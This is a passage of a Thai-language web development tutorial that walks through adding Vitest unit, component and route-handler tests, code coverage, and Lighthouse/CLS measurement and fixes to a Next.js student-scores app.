        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>first-nextjs-app/
├── vitest.config.mts               ← ใหม่: ตั้งค่า Vitest (ขั้นตอนที่ 1)
├── sonar-project.properties        ← ใหม่: ตั้งค่า SonarQube (ขั้นตอนที่ 8)
├── .zap/rules.tsv                  ← ใหม่: ระดับของกฎ ZAP พร้อมเหตุผล (ขั้นตอนที่ 6)
├── next.config.mjs                 ← แก้: Security Headers + CSP (ขั้นตอนที่ 6)
├── package.json, eslint.config.mjs, .gitignore   ← แก้
├── tests/
│   ├── unit/        validation, grades, studentsReducer, ranking (.test.ts)
│   ├── components/  AddStudentForm.test.tsx
│   └── api/         students-id-route.test.ts
├── lib/ranking.ts                  ← ใหม่: แยกการคำนวณอันดับออกจากหน้าเว็บ (ขั้นตอนที่ 8)
├── app/students/page.tsx, app/students/[id]/page.tsx  ← แก้
├── app/components/students/StudentList.tsx            ← แก้ (CLS)
└── hooks/useStudents.ts                                ← แก้ (SonarQube)
score-api/
└── src/server.js                   ← แก้: Security Header ของ API (ขั้นตอนที่ 6)</pre>
</div>

                <div class="step-box">
                    <div class="step-num">ขั้นตอนที่ 1</div>
                    <div class="step-detail">
                        <strong>เตรียมโปรเจกต์ ติดตั้ง Vitest และเขียน Unit Test ชุดแรก</strong>
                        <p><strong>1.1</strong> เปิด Score API แล้วเปิดโปรเจกต์ Next.js บน Branch ใหม่ (ต้อง Merge งานหน่วยที่ 7 เข้า main แล้ว):</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>cd score-api
docker compose up -d
cd ../first-nextjs-app
git switch main
git switch -c feature/quality
docker compose up -d</pre>
</div>
                        <p><strong>1.2</strong> ติดตั้งเครื่องมือทดสอบเป็น devDependencies และติดตั้ง <code class="inline-code">server-only</code> เป็นแพ็กเกจจริง (เหตุผลอยู่ในขั้นตอนที่ 3):</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>docker compose exec app npm install -D vitest @vitejs/plugin-react jsdom @testing-library/react @testing-library/dom @testing-library/user-event @vitest/coverage-v8
docker compose exec app npm install server-only</pre>
</div>
                        <p><strong>1.3</strong> สร้าง <code class="inline-code">vitest.config.mts</code> ที่โฟลเดอร์หลักของโปรเจกต์ (นามสกุล .mts เพราะเป็น ES Module) Vite รุ่นใหม่อ่าน paths จาก tsconfig.json เองด้วย <code class="inline-code">resolve.tsconfigPaths</code> ไม่ต้องติดตั้งปลั๊กอิน vite-tsconfig-paths ตามเอกสารรุ่นเก่า:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">vitest.config.mts</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>import { defineConfig } from "vitest/config";
import react from "@vitejs/plugin-react";

export default defineConfig({
  plugins: [react()],
  resolve: { tsconfigPaths: true }, // ให้ import "@/lib/..." ใช้ได้ในเทสต์ (อ่าน paths จาก tsconfig.json)
  test: {
    environment: "jsdom", // จำลอง DOM ของเบราว์เซอร์ให้ทดสอบคอมโพเนนต์ได้
    include: ["tests/**/*.test.{ts,tsx}"],
    coverage: {
      provider: "v8",
      include: ["lib/**/*.ts", "app/api/**/*.ts", "app/components/**/*.tsx"], // วัดเฉพาะโค้ดตรรกะ ไม่รวมหน้าเว็บ
      reporter: ["text", "lcov"], // lcov ใช้ส่งให้ SonarQube ในขั้นตอนที่ 8
    },
  },
});</pre>
</div>
                        <p><strong>1.4</strong> เพิ่มคำสั่งใน <code class="inline-code">package.json</code> (ส่วน dependencies ถูกเพิ่มโดย npm install แล้ว) และสั่ง ESLint ไม่ตรวจโฟลเดอร์รายงาน coverage:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">package.json (diff: - ลบ, + เพิ่ม)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>@@ -8,3 +8,6 @@
     "start": "next start",
-    "lint": "eslint"
+    "lint": "eslint",
+    "test": "vitest",
+    "test:run": "vitest run",
+    "coverage": "vitest run --coverage"
   },
@@ -13,3 +16,4 @@
     "react": "19.3.0",
-    "react-dom": "19.3.0"
+    "react-dom": "19.3.0",
+    "server-only": "^0.0.1"
   },
@@ -17,2 +21,5 @@
     "@tailwindcss/postcss": "^4.3.5",
+    "@testing-library/dom": "^10.4.2",
+    "@testing-library/react": "^16.3.3",
+    "@testing-library/user-event": "^14.6.15",
     "@types/node": "^26.6.12",
@@ -20,7 +27,11 @@
     "@types/react-dom": "^19.3.0",
+    "@vitejs/plugin-react": "^6.3.1",
+    "@vitest/coverage-v8": "^5.1.2",
     "eslint": "^9",
     "eslint-config-next": "16.4.6",
+    "jsdom": "^31.2.0",
     "tailwindcss": "^4.3.5",
     "tsx": "^4.23.15",
-    "typescript": "^6.0.3"
+    "typescript": "^6.0.3",
+    "vitest": "^5.1.2"
   }</pre>
</div>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">eslint.config.mjs (diff)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>@@ -12,2 +12,4 @@ const eslintConfig = defineConfig([
     "next-env.d.ts",
+    // รายงานที่ vitest --coverage สร้าง (หน่วยที่ 8)
+    "coverage/**",
   ]),</pre>
</div>
                        <p><strong>1.5</strong> สร้างโฟลเดอร์ <code class="inline-code">tests/unit</code> แล้วสร้าง <code class="inline-code">validation.test.ts</code> ตามที่แสดงในเรื่องที่ 8.2 และอีก 2 ไฟล์ต่อไปนี้ สังเกตการทดสอบค่าขอบ (80, 79, 50, 49) และกรณีรายการว่างที่อาจหารด้วยศูนย์:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">tests/unit/grades.test.ts</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>import { describe, expect, it } from "vitest";
import { getGrade, summarize } from "@/lib/grades";
import type { Student } from "@/types/student";

describe("getGrade", () =&gt; {
  it.each([
    [100, "4"],
    [80, "4"],
    [79, "3.5"],
    [50, "1"],
    [49, "0"],
    [-5, "0"],
  ])("คะแนน %i ได้เกรด %s", (score, grade) =&gt; {
    expect(getGrade(score)).toBe(grade);
  });
});

describe("summarize", () =&gt; {
  const list: Student[] = [
    { id: 1, name: "ก", score: 85 },
    { id: 2, name: "ข", score: 47 },
    { id: 3, name: "ค", score: 60 },
  ];

  it("สรุปจำนวน ค่าเฉลี่ย คะแนนสูงสุด และจำนวนที่ผ่าน", () =&gt; {
    expect(summarize(list)).toEqual({ count: 3, average: 64, max: 85, passed: 2 });
  });

  it("เปลี่ยนเกณฑ์ผ่านได้", () =&gt; {
    expect(summarize(list, 70).passed).toBe(1);
  });

  it("รายการว่างไม่หารด้วยศูนย์", () =&gt; {
    expect(summarize([])).toEqual({ count: 0, average: 0, max: 0, passed: 0 });
  });
});</pre>
</div>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">tests/unit/studentsReducer.test.ts</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>import { describe, expect, it } from "vitest";
import { initialStudentsState, studentsReducer } from "@/lib/studentsReducer";

describe("studentsReducer", () =&gt; {
  const ready = studentsReducer(initialStudentsState, {
    type: "load_success",
    students: [{ id: 1, name: "ก", score: 85 }],
  });

  it("load_success เปลี่ยนสถานะเป็น ready", () =&gt; {
    expect(ready.status).toBe("ready");
    expect(ready.students).toHaveLength(1);
  });

  it("add เพิ่มนักศึกษาโดยไม่แก้ State เดิม", () =&gt; {
    const next = studentsReducer(ready, { type: "add", student: { id: 2, name: "ข", score: 70 } });
    expect(next.students).toHaveLength(2);
    expect(ready.students).toHaveLength(1); // ของเดิมต้องไม่เปลี่ยน (Pure Function)
    expect(next).not.toBe(ready);
  });

  it("remove ลบตามรหัส", () =&gt; {
    expect(studentsReducer(ready, { type: "remove", id: 1 }).students).toEqual([]);
  });
});</pre>
</div>
                        <p><strong>1.6</strong> รัน <code class="inline-code">docker compose exec app npm run test:run</code> ต้องได้ <code class="inline-code">Test Files 3 passed</code> และ <code class="inline-code">Tests 21 passed</code> ถ้าต้องการให้รันซ้ำอัตโนมัติทุกครั้งที่บันทึกไฟล์ ใช้ <code class="inline-code">npm test</code> (Watch Mode กด q เพื่อออก)</p>
                    </div>
                </div>

                <div class="step-box">
                    <div class="step-num">ขั้นตอนที่ 2</div>
                    <div class="step-detail">
                        <strong>ทดสอบคอมโพเนนต์และ Route Handler ด้วย Testing Library และ vi.mock</strong>
                        <p><strong>2.1</strong> สร้าง <code class="inline-code">tests/components/AddStudentForm.test.tsx</code> ตามที่แสดงในเรื่องที่ 8.3 (ต้องมี <code class="inline-code">afterEach(cleanup)</code> เพราะไม่ได้เปิด globals ของ Vitest ไว้ DOM ของเทสต์ก่อนหน้าจะค้างอยู่)</p>
                        <p><strong>2.2</strong> สร้าง <code class="inline-code">tests/api/students-id-route.test.ts</code> ทดสอบ Route Handler ของหน่วยที่ 7 ทั้ง 4 กรณี (200, 400, 404, 502) โดยแทนที่ DAL ด้วย Mock:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">tests/api/students-id-route.test.ts</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>import { beforeEach, describe, expect, it, vi } from "vitest";
import { getStudent } from "@/lib/students";
import { GET } from "@/app/api/students/[id]/route";

// แทนที่ DAL ทั้งไฟล์ด้วย Mock: เทสต์นี้ตรวจเฉพาะตรรกะของ Route Handler ไม่เรียก Score API จริง
vi.mock("@/lib/students", () =&gt; ({ getStudent: vi.fn() }));
const mockedGetStudent = vi.mocked(getStudent);

// สร้างอาร์กิวเมนต์แบบเดียวกับที่ Next.js ส่งให้ (params เป็น Promise)
function call(id: string) {
  const request = new Request(`http://localhost/api/students/${id}`);
  return GET(request, { params: Promise.resolve({ id }) });
}

describe("GET /api/students/[id]", () =&gt; {
  beforeEach(() =&gt; {
    mockedGetStudent.mockReset(); // ล้างค่าและประวัติการเรียกของ Mock ก่อนทุกเทสต์
  });

  it("200 พร้อมข้อมูลนักศึกษา", async () =&gt; {
    mockedGetStudent.mockResolvedValue({ id: 2, name: "สมหญิง รักเรียน", score: 92 });
    const res = await call("2");
    expect(res.status).toBe(200);
    expect(await res.json()).toEqual({ id: 2, name: "สมหญิง รักเรียน", score: 92 });
    expect(mockedGetStudent).toHaveBeenCalledWith(2);
  });

  it("400 เมื่อรหัสไม่ใช่จำนวนเต็มบวก โดยไม่เรียก DAL เลย", async () =&gt; {
    for (const id of ["abc", "0", "-3", "2.5"]) {
      expect((await call(id)).status).toBe(400);
    }
    expect(mockedGetStudent).not.toHaveBeenCalled();
  });

  it("404 เมื่อไม่พบนักศึกษา", async () =&gt; {
    mockedGetStudent.mockResolvedValue(null);
    const res = await call("999");
    expect(res.status).toBe(404);
    expect(await res.json()).toEqual({ message: "ไม่พบนักศึกษารหัส 999" });
  });

  it("502 และไม่เปิดเผยรายละเอียดของ Error เมื่อ Score API ล่ม", async () =&gt; {
    mockedGetStudent.mockRejectedValue(new Error("connect ECONNREFUSED 10.0.0.5:4000"));
    const res = await call("1");
    expect(res.status).toBe(502);
    expect(JSON.stringify(await res.json())).not.toContain("ECONNREFUSED");
  });
});</pre>
</div>
                        <p>
                            <code class="inline-code">vi.mock</code> ถูกย้ายไปทำงานก่อน import ทุกบรรทัดโดยอัตโนมัติ (Hoisting) จึงเขียนไว้ใต้ import ได้ และ <code class="inline-code">vi.mocked()</code> บอก TypeScript ว่าฟังก์ชันนี้เป็น Mock แล้ว เรียก <code class="inline-code">mockResolvedValue</code> ได้โดยไม่มี Type Error
                        </p>
                        <p><strong>2.3</strong> รันทั้งหมดแบบแสดงชื่อทุกเทสต์:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>docker compose exec app npx vitest run --reporter=verbose</pre>
</div>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>
 RUN  v5.1.2 /app

 ✓ tests/unit/grades.test.ts &gt; getGrade &gt; คะแนน 100 ได้เกรด 4 6ms
 ✓ tests/unit/grades.test.ts &gt; getGrade &gt; คะแนน 80 ได้เกรด 4 1ms
 ✓ tests/unit/grades.test.ts &gt; getGrade &gt; คะแนน 79 ได้เกรด 3.5 0ms
 ✓ tests/unit/grades.test.ts &gt; getGrade &gt; คะแนน 50 ได้เกรด 1 0ms
 ✓ tests/unit/grades.test.ts &gt; getGrade &gt; คะแนน 49 ได้เกรด 0 0ms
 ✓ tests/unit/grades.test.ts &gt; getGrade &gt; คะแนน -5 ได้เกรด 0 0ms
 ✓ tests/unit/grades.test.ts &gt; summarize &gt; สรุปจำนวน ค่าเฉลี่ย คะแนนสูงสุด และจำนวนที่ผ่าน 2ms
 ✓ tests/unit/grades.test.ts &gt; summarize &gt; เปลี่ยนเกณฑ์ผ่านได้ 1ms
 ✓ tests/unit/grades.test.ts &gt; summarize &gt; รายการว่างไม่หารด้วยศูนย์ 2ms
 ✓ tests/unit/studentsReducer.test.ts &gt; studentsReducer &gt; load_success เปลี่ยนสถานะเป็น ready 4ms
 ✓ tests/unit/studentsReducer.test.ts &gt; studentsReducer &gt; add เพิ่มนักศึกษาโดยไม่แก้ State เดิม 2ms
 ✓ tests/unit/studentsReducer.test.ts &gt; studentsReducer &gt; remove ลบตามรหัส 0ms
 ✓ tests/unit/validation.test.ts &gt; parseStudentInput &gt; รับข้อมูลที่ถูกต้อง และตัดช่องว่างหัวท้าย 6ms
 ✓ tests/unit/validation.test.ts &gt; parseStudentInput &gt; แจ้ง Error เมื่อชื่อว่าง 1ms
 ✓ tests/unit/validation.test.ts &gt; parseStudentInput &gt; ปฏิเสธคะแนน "" 1ms
 ✓ tests/unit/validation.test.ts &gt; parseStudentInput &gt; ปฏิเสธคะแนน "150" 1ms
 ✓ tests/unit/validation.test.ts &gt; parseStudentInput &gt; ปฏิเสธคะแนน "-1" 0ms
 ✓ tests/unit/validation.test.ts &gt; parseStudentInput &gt; ปฏิเสธคะแนน "7.5" 0ms
 ✓ tests/unit/validation.test.ts &gt; parseStudentInput &gt; ปฏิเสธคะแนน "abc" 0ms
 ✓ tests/unit/validation.test.ts &gt; parseStudentInput &gt; รับคะแนนขอบเขต 0 และ 100 1ms
 ✓ tests/unit/validation.test.ts &gt; parseStudentInput &gt; ปฏิเสธชื่อที่ยาวเกิน 100 ตัวอักษร 2ms
 ✓ tests/api/students-id-route.test.ts &gt; GET /api/students/[id] &gt; 200 พร้อมข้อมูลนักศึกษา 20ms
 ✓ tests/api/students-id-route.test.ts &gt; GET /api/students/[id] &gt; 400 เมื่อรหัสไม่ใช่จำนวนเต็มบวก โดยไม่เรียก DAL เลย 4ms
 ✓ tests/api/students-id-route.test.ts &gt; GET /api/students/[id] &gt; 404 เมื่อไม่พบนักศึกษา 1ms
 ✓ tests/api/students-id-route.test.ts &gt; GET /api/students/[id] &gt; 502 และไม่เปิดเผยรายละเอียดของ Error เมื่อ Score API ล่ม 2ms
 ✓ tests/components/AddStudentForm.test.tsx &gt; AddStudentForm &gt; ส่งชื่อที่ตัดช่องว่างแล้วและคะแนนเป็นตัวเลข แล้วล้างฟอร์มเมื่อสำเร็จ 199ms
 ✓ tests/components/AddStudentForm.test.tsx &gt; AddStudentForm &gt; ปิดปุ่มระหว่างรอ และคงค่าที่กรอกไว้เมื่อบันทึกไม่สำเร็จ 49ms

 Test Files  5 passed (5)
      Tests  27 passed (27)
   Start at  07:37:23
   Duration  2.28s (environment 83%, transform 7%, import 6%, tests 4%, worker 1%)</pre>
</div>
                        <p><strong>2.4 ข้อผิดพลาดที่เจอจริงระหว่างเขียนเทสต์นี้:</strong> ตอนแรก beforeEach เขียนเป็น <code class="inline-code">beforeEach(() =&gt; mockedGetStudent.mockReset());</code> (Arrow Function ไม่มีปีกกา) ผลคือเทสต์ 502 ล้มทั้งที่โค้ด Route Handler ถูกต้อง:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre> FAIL  tests/api/students-id-route.test.ts &gt; GET /api/students/[id] &gt; 502 และไม่เปิดเผยรายละเอียดของ Error เมื่อ Score API ล่ม
Error: connect ECONNREFUSED 10.0.0.5:4000
 ❯ tests/api/students-id-route.test.ts:41:40
     39|
     40|   it("502 และไม่เปิดเผยรายละเอียดของ Error เมื่อ Score API ล่ม", async…
     41|     mockedGetStudent.mockRejectedValue(new Error("connect ECONNREFUSED…
       |                                        ^
     42|     const res = await call("1");
     43|     expect(res.status).toBe(502);

⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯⎯[1/1]⎯</pre>
</div>
                        <p>สาเหตุ: Arrow Function ที่ไม่มีปีกกาคืนค่าของ <code class="inline-code">mockReset()</code> ซึ่งก็คือตัว Mock เอง และ Vitest ถือว่าฟังก์ชันที่ beforeEach คืนมาเป็น <strong>ฟังก์ชันเก็บกวาดที่ต้องเรียกหลังจบเทสต์</strong> จึงเรียก Mock ที่ตั้งให้โยน Error อีกครั้งนอกเทสต์ แก้ด้วยการใส่ปีกกาตามโค้ดด้านบน บทเรียน: <strong>เมื่อเทสต์ล้ม ให้สงสัยทั้งโค้ดและเทสต์</strong></p>
                    </div>
                </div>

                <div class="step-box">
                    <div class="step-num">ขั้นตอนที่ 3</div>
                    <div class="step-detail">
                        <strong>วัด Code Coverage</strong>
                        <p><strong>3.1</strong> รัน <code class="inline-code">docker compose exec app npm run coverage</code> จะได้ตาราง Coverage ในเทอร์มินัล และโฟลเดอร์ <code class="inline-code">coverage/</code> ที่มี <code class="inline-code">lcov.info</code> (ใช้กับ SonarQube) และรายงาน HTML ดับเบิลคลิก <code class="inline-code">coverage\lcov-report\index.html</code> ใน File Explorer ได้หน้าแบบรูปที่ 8.2 คลิกชื่อไฟล์จะเห็นบรรทัดที่ยังไม่มีเทสต์เป็นสีแดง (โฟลเดอร์ coverage อยู่ใน .gitignore ของ Next.js แล้ว ไม่ต้อง commit)</p>
                        <p><strong>3.2</strong> ถ้าข้ามการติดตั้ง <code class="inline-code">server-only</code> ในขั้นตอนที่ 1.2 จะเห็นข้อความ <code class="inline-code">Failed to parse file:///app/lib/session.ts. Excluding it from coverage.</code> และ <code class="inline-code">Expected `from` but found `{`</code> สำหรับไฟล์ที่ขึ้นต้นด้วย <code class="inline-code">import "server-only"</code> ทั้ง 3 ไฟล์ เพราะ Next.js มีแพ็กเกจนี้ซ่อนอยู่ภายใน แต่ Vitest หาไม่พบ ไฟล์เหล่านั้นจึงหายไปจากรายงานโดยไม่มี Error ให้สังเกต (Coverage ดูสูงเกินจริง)</p>
                        <p><strong>3.3</strong> อ่านผล: Route Handler <code class="inline-code">[id]</code> ได้ 100% ส่วน <code class="inline-code">lib/api.ts</code>, <code class="inline-code">lib/students.ts</code> และคอมโพเนนต์ส่วนใหญ่ยังเป็น 0% เป็นงานในใบงานที่ 8 ตัวเลขรวมไม่ใช่เป้าหมาย สิ่งสำคัญคือโค้ดที่มีตรรกะและมีความเสี่ยงต้องมีเทสต์</p>
                    </div>
                </div>

                <div class="step-box">
                    <div class="step-num">ขั้นตอนที่ 4</div>
                    <div class="step-detail">
                        <strong>วัดประสิทธิภาพด้วย Lighthouse และ PerformanceObserver แล้วแก้ CLS</strong>
                        <p><strong>4.1</strong> การวัดต้องทำกับ Production Build จึงหยุดโหมดพัฒนาแล้ว Build และ Start (หน้าต่างนี้ค้างไว้ ใช้ต่อถึงขั้นตอนที่ 6):</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">PowerShell</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>docker compose down
docker compose run --rm --service-ports app sh -c "npm run build &amp;&amp; npm run start"</pre>
</div>
                        <p><strong>4.2 Lighthouse:</strong> เปิดหน้าต่าง InPrivate ของ Edge (Ctrl+Shift+N) ไปที่ <code class="inline-code">http://localhost:3000/students</code> กด F12 → แท็บ <strong>Lighthouse</strong> → Mode: Navigation, Device: Desktop, เลือกทั้ง 4 หมวด → <strong>Analyze page load</strong> บันทึกภาพคะแนนไว้ แล้วเลื่อนอ่านหัวข้อ Diagnostics ว่าแนะนำอะไร</p>
                        <p><strong>4.3 วัด CLS และหาว่าองค์ประกอบใดขยับ:</strong> รีเฟรชหน้า /students แล้ววางโค้ดนี้ในแท็บ Console (ครั้งแรกเบราว์เซอร์อาจให้พิมพ์ <code class="inline-code">allow pasting</code> ก่อน):</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">JavaScript (วางใน Console ของ DevTools)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>let total = 0;
new PerformanceObserver((list) =&gt; {
  for (const e of list.getEntries()) {
    if (e.hadRecentInput) continue;
    total += e.value;
    console.log("shift", e.value.toFixed(3), e.sources.map((s) =&gt; `${s.node?.nodeName} y ${s.previousRect.y}→${s.currentRect.y}`));
  }
  console.log("CLS รวม =", total.toFixed(3));
}).observe({ type: "layout-shift", buffered: true });</pre>
</div>
                        <p>ผลจริงก่อนแก้: <strong>CLS รวม = 0.179</strong> (ควรปรับปรุง) และองค์ประกอบที่ขยับคือ <code class="inline-code">FOOTER</code> ที่ค่า y เพิ่มขึ้นมาก (ถูกดันลง) เมื่อตรวจในแท็บ Elements พบว่า fallback ของ Suspense สูงเพียง 248 พิกเซล แต่ส่วนรายชื่อจริงสูง 656 พิกเซล เพราะ fallback ของ Suspense เป็นข้อความบรรทัดเดียว และสถานะกำลังโหลดของรายชื่อเตี้ยกว่ารายชื่อจริง</p>
                        <p><strong>4.4</strong> แก้ทั้ง 2 จุดให้จองพื้นที่ใกล้เคียงของจริง:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">app/students/page.tsx (diff)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>@@ -22,3 +22,4 @@ export default function StudentsPage() {
       {/* สิทธิ์ของผู้ใช้มาจาก Cookie (ข้อมูลของคำขอ) จึงต้องอยู่ใน Suspense */}
-      &lt;Suspense fallback={&lt;p className="text-slate-500"&gt;⏳ กำลังโหลด...&lt;/p&gt;}&gt;
+      {/* fallback สูงใกล้เคียงของจริง (หน่วยที่ 8): ไม่ให้ Footer กระโดดตอนข้อมูลมาถึง ลดค่า CLS */}
+      &lt;Suspense fallback={&lt;div aria-busy="true" className="min-h-[600px] animate-pulse rounded-xl bg-slate-100" /&gt;}&gt;
         &lt;BoardForCurrentUser /&gt;</pre>
</div>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">app/components/students/StudentList.tsx (diff)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>@@ -14,3 +14,4 @@ export default function StudentList({ students, total, loading, query, onDelete
   if (loading &amp;&amp; total === 0) {
-    return &lt;p className="rounded-xl bg-white p-8 text-center text-slate-500 shadow"&gt;⏳ กำลังโหลดข้อมูล...&lt;/p&gt;;
+    // จองพื้นที่เท่ารายชื่อประมาณ 6 แถว ไม่ให้ส่วนล่างของหน้าถูกดันลงเมื่อข้อมูลมาถึง (CLS)
+    return &lt;p className="min-h-[340px] rounded-xl bg-white p-8 text-center text-slate-500 shadow"&gt;⏳ กำลังโหลดข้อมูล...&lt;/p&gt;;
   }</pre>
</div>
                        <p>กด Ctrl+C ที่หน้าต่างเซิร์ฟเวอร์ แล้วรันคำสั่งในข้อ 4.1 อีกครั้ง วัดซ้ำได้ <strong>CLS รวม = 0.061</strong> อยู่ในช่วง "ดี" (ไม่เกิน 0.1) ตามรูปที่ 8.3</p>
